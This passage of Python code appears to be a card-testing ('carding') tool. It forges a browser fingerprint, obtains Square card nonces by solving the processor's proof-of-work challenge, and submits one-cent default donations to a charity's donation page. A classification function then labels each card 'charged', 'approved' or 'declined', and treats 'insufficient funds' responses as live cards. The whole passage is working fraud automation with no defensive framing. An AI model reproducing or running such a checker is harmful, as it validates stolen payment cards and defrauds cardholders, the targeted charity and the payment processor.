d784uPqsvvs6xSmUz07O+9ApaOShoUDLMBr6ErK8jVsIfufsxZuPwdrOhL8xL2tahNRX9TnIHPmKPnN8F8RTZ3nDgZY91lW9r8LG2QgMl+4DLPjuYRjEeuzqf+qj+gr22bev1p3yleMz3/rGFCYCtEzjp3OAE4qrYdlX8Npn1+sw4L5/OADbLIMIGyV8GJP6pj6Cfa22v0++kY/kq+rqwJKaKhIDumCNE4TP2WeDe6iFstJ5PPDj28Zi6SjnV/BK5btATn1S38A+VnZHvqBPHN9U1iV0/QcAAAD//8wAE/cAAAAGSURBVAMAooGvKK3dw4sAAAAASUVORK5CYII=","text":"data:image/png;base64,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"},"touch_support":{"maxTouchPoints":0,"touchEvent":false,"touchStart":false},"vendor_flavors":["chrome"],"color_gamut":"srgb","forced_colors":false,"monochrome":0,"contrast":0,"reduced_motion":true,"hdr":false,"math":{"acos":1.4473588658278522,"acosh":709.889355822726,"acoshPf":355.291251501643,"asin":0.12343746096704435,"asinh":0.881373587019543,"asinhPf":0.8813735870195429,"atanh":0.5493061443340549,"atanhPf":0.5493061443340549,"atan":0.4636476090008061,"sin":0.8178819121159085,"sinh":1.1752011936438014,"sinhPf":2.534342107873324,"cos":-0.8390715290095377,"cosh":1.5430806348152437,"coshPf":1.5430806348152437,"tan":-1.4214488238747245,"tanh":0.7615941559557649,"tanhPf":0.7615941559557649,"exp":2.718281828459045,"expm1":1.7182818284590453,"expm1Pf":1.718281828459045,"log1p":2.3978952727983707,"log1pPf":2.3978952727983707,"powPI":1.9275814160560206e-50},"video_card":{"vendor":"Google Inc. (Intel)","renderer":"ANGLE (Intel, Intel(R) UHD Graphics (0x00004628) Direct3D11 vs_5_0 ps_5_0, D3D11)"},"pdf_viewer_enabled":true}',
                        'fingerprint': '91af99355e865882b7e97a4fcba39ca9',
                        'version': 'fingerprint-v2',
                    },
                ],
                'timezone': '-330',
                'website_url': f'{SITE_URL}/',
            },
            'client_id': CLIENT_ID,
            'instance_id': instance_id,
            'location_id': LOCATION_ID,
            'payment_method_tracking_id': payment_method_tracking_id,
            'session_id': session_id,
            'card_data': card_data,
            'pow_counter': pow_counter,
        }

        response = session.post(
            'https://pci-connect.squareup.com/v2/card-nonce',
            params=params,
            headers=headers,
            json=json_data,
            timeout=30,
        )

        attempts = 0
        card_nonce = None
        while True:
            attempts += 1
            try:
                payload = response.json()
            except ValueError as exc:
                raise RuntimeError(
                    f'card-nonce non-JSON: status={response.status_code} '
                    f'body={response.text[:500]!r}'
                ) from exc
            raw_nonce = payload.get('card_nonce')
            if isinstance(raw_nonce, str) and raw_nonce.strip():
                card_nonce = raw_nonce.strip()
                break
            next_prefix = payload.get('pow_prefix', payload.get('powPrefix'))
            if next_prefix is not None and attempts < 20:
                json_data['pow_counter'] = compute_pow_counter(
                    CLIENT_ID, LOCATION_ID, session_id, instance_id, next_prefix
                )
                params['_'] = str(time.time() * 1000)
                response = session.post(
                    'https://pci-connect.squareup.com/v2/card-nonce',
                    params=params,
                    headers=headers,
                    json=json_data,
                    timeout=30,
                )
                continue
            raise RuntimeError(
                f"Square card-nonce failed: status={response.status_code} "
                f"body={payload.get('errors', payload)}"
            )

        source_id = card_nonce if card_nonce.startswith('cnon:') else f'cnon:{card_nonce}'
        donate_amount = os.environ.get('DONATE_AMOUNT', '0.01').strip()
        donate_email = os.environ.get('DONATE_EMAIL', '').strip()
        donate_fund = os.environ.get('DONATE_FUND', 'general').strip() or 'general'
        if not re.fullmatch(r'\d+(?:\.\d{1,2})?', donate_amount) or float(donate_amount) <= 0:
            raise RuntimeError('DONATE_AMOUNT must be a positive USD amount with up to 2 decimals')

        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'max-age=0',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://rec-safe.com',
            'priority': 'u=0, i',
            'referer': 'https://rec-safe.com/donate/',
            'sec-ch-ua': SEC_CH_UA,
            'sec-ch-ua-mobile': SEC_CH_UA_MOBILE,
            'sec-ch-ua-platform': SEC_CH_UA_PLATFORM,
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': user_agent,
        }
        data = {
            'fg_t': fg_t,
            'fund': donate_fund,
            'email': donate_email,
            'amount': donate_amount,
            'source_id': source_id,
        }
        response = session.post('https://rec-safe.com/donate/', headers=headers, data=data, timeout=45)
        donate_message, processor_code, donate_result = parse_donate_response(response)
        elapsed = round((time.perf_counter() - t0) * 1000)
        return {
            'status': 'ok',
            'result': donate_result,
            'code': processor_code or '',
            'message': donate_message or '',
            'response': donate_message or response.text[:300],
            'http': response.status_code,
            'elapsed': elapsed,
        }
    finally:
        try:
            session._s.close()
        except Exception:
            pass


_LIVE_HINTS = (
    'insufficient', 'insufficient_funds', 'insufficient funds', 'nsf',
)
_DECLINE_HINTS = (
    'declin', 'do not honor', 'invalid card', 'expired', 'incorrect',
    'cvv', 'cvc', 'card_declined', 'card declined', 'failed', 'failed',
    'not authorized', 'authorization failed', 'rejected', 'error',
)
_SUCCESS_HINTS = (
    'thank', 'success', 'approved', 'charged', 'paid', 'complete',
    'receipt', 'donation received', 'payment successful',
)


def classify(result: dict | None) -> str:
    """Map a run_check result to charged | approved | declined | error."""
    if not isinstance(result, dict):
        return 'error'
    msg = str(result.get('message') or result.get('response') or '')
    code = str(result.get('code') or '')
    flag = str(result.get('result') or '').lower()
    low = f'{code} {msg}'.lower()
    http = int(result.get('http') or 0)
    # The site's green gc-flash success class is authoritative regardless of
    # the server-generated wording.
    if flag == 'success':
        return 'charged'
    if http >= 500 or http == 0:
        return 'error'
    if any(h in low for h in _LIVE_HINTS):
        return 'approved'
    if flag == 'error':
        # Only a processor-generated code is a real decline verdict. A generic
        # site flash has no code and is retried instead of shown as a result.
        return 'declined' if code else 'error'
    if any(h in low for h in _DECLINE_HINTS):
        return 'declined'
    if any(h in low for h in _SUCCESS_HINTS):
        return 'charged'
    if http == 200 and msg and flag != 'unknown':
        return 'approved'
    return 'error' if http >= 400 else 'declined'


def should_retry(result: dict | None) -> bool:
    if not isinstance(result, dict):
        return True
    flag = str(result.get('result') or '').lower()
    if flag in ('error', 'unknown') and not str(result.get('code') or '').strip():
        return True
    try:
        http = int(result.get('http') or 0)
    except (TypeError, ValueError):
        http = 0
    return http == 0 or http >= 500
